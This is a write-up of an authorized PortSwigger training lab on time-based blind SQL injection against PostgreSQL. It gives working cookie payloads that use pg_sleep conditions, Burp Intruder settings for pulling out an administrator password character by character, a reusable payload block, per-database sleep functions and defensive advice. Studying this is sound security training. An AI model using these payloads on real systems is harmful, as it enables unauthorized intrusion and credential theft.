# Blind SQL injection with time delays and information retrieval

**Lab:** PortSwigger Web Security Academy, *SQL injection: blind, time delays and information retrieval* (Practitioner)  
**Database:** PostgreSQL  
**Injection point:** the `TrackingId` cookie  
**Goal:** log in as `administrator` by extracting their password, with no visible feedback at all, using time delays.  
**Solved:** December 19, 2026

> Authorized PortSwigger training lab. The lab instance URL and the extracted
> password are randomized per session and expire, so neither is a real secret.

---

## What's actually going on here

Same setup as the earlier blind labs: the shop drops a `TrackingId` cookie on
every visitor and looks it up in the database on each page load. The value goes
straight into the SQL string, so I can close the quote and attach my own SQL.

What's different here is that I get *nothing* back. The query result is never
printed. The page doesn't change whether the query returns rows or not. And the
app catches database errors cleanly, so I can't even use a 500 as a signal the way
I did on the error-based lab. Every oracle I've used before is gone.

The one thing I still have is time. SQL runs synchronously, so if I can make the
database pause before it answers, the whole HTTP response is held up by exactly
that long. So I build a condition that sleeps when it's true and returns instantly
when it's false, and I read the answer off the clock. Slow response means true,
fast means false. That single bit, delivered through timing instead of content, is
enough to read the whole admin password.

<picture>
  <source media="(prefers-color-scheme: dark)" srcset="images/time-delays-flow-dark.svg">
  <img alt="The timing oracle. A CASE expression calls pg_sleep only when my condition is true, so a true test holds the HTTP response for a few seconds and a false test returns instantly. Nothing is printed; slow versus fast is the only yes/no signal." src="images/time-delays-flow-light.svg">
</picture>

---

## Step 1. Prove I can trigger a delay (and fingerprint the database)

First I need a sleep that actually fires. On PostgreSQL the function is
`pg_sleep(seconds)`. I stack a brand new statement after the cookie value with a
semicolon, which has to be URL-encoded as `%3b` or it ends the cookie early:

```
TrackingId=x'%3bSELECT CASE WHEN (1=1) THEN pg_sleep(10) ELSE pg_sleep(0) END--
```

`CASE WHEN (1=1)` is always true, so it runs `pg_sleep(10)` and the response hangs
for ten seconds. In Repeater the response time sits at the bottom right, and
mine jumped from a couple hundred milliseconds to about 10,000ms.

This step doubles as database fingerprinting. The [PortSwigger SQL injection cheat sheet](https://portswigger.net/web-security/sql-injection/cheat-sheet) lists a different
sleep for every database, and only PostgreSQL's `pg_sleep` works here. The fact
that it fired a delay confirms I'm talking to PostgreSQL, before I've extracted a
single thing.

---

## Step 2. Point the oracle at real table data

`1=1` proves the sleep works but doesn't ask anything useful. I need the condition
to depend on the `users` table, so I add a `FROM` clause (a SELECT can't see a
column without one) and a `WHERE` to pin the admin row:

```
TrackingId=x'%3bSELECT CASE WHEN (1=1) THEN pg_sleep(10) ELSE pg_sleep(0) END FROM users WHERE username='administrator'--
```

This sleeps for the admin row and runs fast for a username that doesn't exist. Now
my oracle reads live table data, not a hardcoded constant.

![WHERE username='administrator': 10,240 millis. The admin row exists, so the CASE runs and sleeps.](images/time-delays-admin-exists.png)

![Same payload with WHERE username='notauser': 146 millis. No matching row, so pg_sleep never runs.](images/time-delays-notauser.png)

---

## Step 3. Find the password length

Before extracting characters it helps to know how many there are, so I can size the
automated run later. `LENGTH` gives it, and I ask "is it longer than N?" for a number I pick:

```
TrackingId=x'%3bSELECT CASE WHEN (LENGTH(password)>19) THEN pg_sleep(10) ELSE pg_sleep(0) END FROM users WHERE username='administrator'--
```

`>19` was slow, `>20` was fast, so the length is exactly **20**.

---

## Step 4. Extract the first character by hand

`SUBSTRING(password, position, 1)` grabs a single character so I can test it. I did
the first character by hand, halving the alphabet each time, to get a feel for the technique:

```
TrackingId=x'%3bSELECT CASE WHEN (SUBSTRING(password,1,1)>'m') THEN pg_sleep(10) ELSE pg_sleep(0) END FROM users WHERE username='administrator'--
```

`>'m'` slow means the character is in the back half of the alphabet. I kept
splitting the surviving range (`>'s'`, `>'w'`, `>'u'`) until it was down to one
letter, then confirmed with `=`. Five tests and I had character one: **u**.

![The confirm: SUBSTRING(password,1,1) = 'u' sleeps for 10,223 millis. Character one is u.](images/time-delays-char1.png)

Doing that by hand for all twenty characters would take a long time, so I moved
the rest to Burp Intruder.

---

## Step 5. Automate the rest with Burp Intruder

<picture>
  <source media="(prefers-color-scheme: dark)" srcset="images/time-delays-extract-flow-dark.svg">
  <img alt="Turning the timing oracle into the password. Each request asks SUBSTRING(password,1,1)='a', one character at a time. Burp Intruder sweeps the positions in a cluster-bomb attack with pg_sleep(3), I sort by response time so the slow rows stand out as hits, and the admin password comes out one character at a time, one request at a time to keep the timing clean." src="images/time-delays-extract-flow-light.svg">
</picture>

1. Send the request to **Intruder**.
2. Switch the comparison to `=` (an exact match, so a hit means I found the exact
   character) and mark **two** payload positions with `§`:
   ```
   SUBSTRING(password,§1§,1)='§a§'
   ```
   - Position 1 is the character index.
   - Position 2 is the letter I'm guessing.
3. Attack type **Cluster bomb**, which tries every combination of the two
   positions.
4. **Payloads:**
   - Set 1 (index): payload type **Numbers**, `1` to `20`, step `1`.
   - Set 2 (letter): payload type **Brute forcer**, charset
     `abcdefghijklmnopqrstuvwxyz0123456789`, length `1`.
5. Drop the sleep to `pg_sleep(3)` so the run finishes faster, 3s is still easy
   to spot against the baseline.
6. In the **Resource pool**, set **max concurrent requests to 1**. This is a timing
   attack, so parallel requests compete for resources and muddy the response times.
   One at a time keeps each measurement clean.

![The Cluster bomb setup: two payload positions in the SUBSTRING condition, pg_sleep(3), and the 36-character brute forcer charset. 20 positions times 36 guesses is 720 requests.](images/time-delays-intruder-setup.png)

A note on waiting: I'm on the free Community Edition of Burp, which throttles
Intruder. 720 requests, one at a time, with a 3 second sleep on every correct
guess, the full run took over an hour and a half. Watching it crawl was a pretty
effective sales pitch for Burp Pro. Well played, PortSwigger.

### Reading the results

Status is `200` on every request, so that column is useless here. The one that
matters is the response time. I add the **Response received** column and sort by
it. Wrong guesses come back in a few hundred milliseconds. The correct ones sit up
around 3,000ms, roughly one per position. I read Payload 1 (the position) and
Payload 2 (the letter) off each slow row and put them in order.

![The results sorted by response time. Every slow row is a correct character; its position is in Payload 1 and the letter in Payload 2. The Payload 2 column is redacted here so the writeup doesn't spell out the password.](images/time-delays-intruder-redacted.png)

It wasn't perfectly clean. Two positions needed a judgment call:

- **Position 12 had two slow rows**, a `t` at ~4,000ms and an `i` at ~3,100ms. Only
  one can be right. The genuine `pg_sleep(3)` hits all clustered tightly around
  3,100 to 3,200ms, and the `i` sat right in that band while the `t` was an outlier
  almost a second higher. I don't know exactly why that one wrong guess came back
  slow (server-side jitter on a shared lab box, a stalled connection, Burp's own
  throttling), but it clearly didn't fit the pattern of the real hits. I went with
  the more consistent time, `i`, and the login later confirmed it.
- **Position 17 had no slow row at all.** I'd stopped the attack once I had the
  other 19, before it tried the last couple of digits there. I'd narrowed it to `8`
  or `9`, so rather than go back to Repeater I just tried logging in with each. `9`
  worked, so 17 is `9`.

**Result:** the admin password, one character at a time (mine started `uz` and
ended `bt`, masked here). Log in as `administrator` with it:

![Logged in as administrator; the lab banner reads "Congratulations, you solved the lab!"](images/time-delays-solved.png)

---

## Mistakes I actually made

**1. I grabbed the wrong database's syntax.** The cheat sheet lists the time-delay
payload for every database stacked together, and my first attempt mashed Microsoft
SQL Server's `WAITFOR DELAY` and Oracle's `FROM dual` into a PostgreSQL payload.
None of it ran. The lesson that stuck: time-delay syntax is database-specific, and
the right way to think about it is to fingerprint first, then use that database's
function.

**2. Both CASE branches have to return the same type.** I had
`THEN pg_sleep(10) ELSE 'a'`. `pg_sleep` returns one type and `'a'` is text, so
PostgreSQL threw a type error, and because the app swallows errors quietly I got no
delay and no explanation. Making the ELSE `pg_sleep(0)` so both branches match
fixed it. The silent-failure part is what made this one hard to debug.

**3. I didn't get how a constant condition could ever change the result.** If
`1=1` is always true, how does the delay depend on whether the admin row exists? It
clicked once I understood that a SELECT runs its expression once per row it gets
back. No rows, and `pg_sleep` never runs at all, true condition or not. The `WHERE`
is what actually asks the question. `1=1` is just the standing instruction for when
a row does show up.

**4. I forgot to encode the semicolon.** A literal `;` ends one cookie and starts
another, so my stacked statement never reached the query. Encoding it as `%3b` is
what let the whole payload through. Worth remembering that the injection point
being a cookie changes which characters you have to encode.

**5. A timing oracle is noisy, so I had to read the signal, not one number.** The
Intruder run wasn't a clean 20-for-20. One position gave me two "slow" rows: a wrong
guess came back nearly a second above the real hits, which clustered tightly around
3,100ms. I can't say for sure what slowed that one request (server load, a stalled
connection, Burp's throttling), and that's the point: with a time-based attack a
single reading can lie. Trust the cluster, not one number, and confirm anything shaky
another way. Here, the login settled it.

---

## Reusable time-based blind payload block

```sql
-- 1. Prove the delay fires (and confirm PostgreSQL)
x'%3bSELECT CASE WHEN (1=1) THEN pg_sleep(10) ELSE pg_sleep(0) END--

-- 2. Make the oracle read real table data
x'%3bSELECT CASE WHEN (1=1) THEN pg_sleep(10) ELSE pg_sleep(0) END FROM users WHERE username='administrator'--

-- 3. Find the password length (change the number until slow flips to fast)
x'%3bSELECT CASE WHEN (LENGTH(password)>19) THEN pg_sleep(10) ELSE pg_sleep(0) END FROM users WHERE username='administrator'--

-- 4. Extract one character at a time (sweep position and letter)
x'%3bSELECT CASE WHEN (SUBSTRING(password,1,1)='a') THEN pg_sleep(10) ELSE pg_sleep(0) END FROM users WHERE username='administrator'--
```

The sleep function is the part that changes per database:

- **PostgreSQL:** `pg_sleep(10)`
- **Microsoft SQL Server:** `WAITFOR DELAY '0:0:10'`
- **MySQL:** `SLEEP(10)`
- **Oracle:** `dbms_pipe.receive_message(('a'),10)`

---

## How you defend against it

- **Parameterized queries (prepared statements).** The real fix. The query text and
  the data are sent separately, so the cookie value is only ever a value to look up,
  never SQL to run. No injection point, because code and data never mix.
- **Least privilege.** The app's database account shouldn't be able to read the
  `users` table at all. A successful injection then steals less.
- **Input validation and WAFs.** Defense in depth, not a substitute. Time-based
  blind is slow and noisy, so rate limiting and monitoring for streams of
  near-identical requests can catch it, but they don't close the hole.

The thing that stuck with me on this one: even with every visible signal taken
away, no printed result, no error, no content difference, the vulnerability was
still fully exploitable through timing alone. Taking away the feedback didn't fix
the bug, it just changed which side channel I read it from. The only thing that
actually closes it is not building the query by hand in the first place.
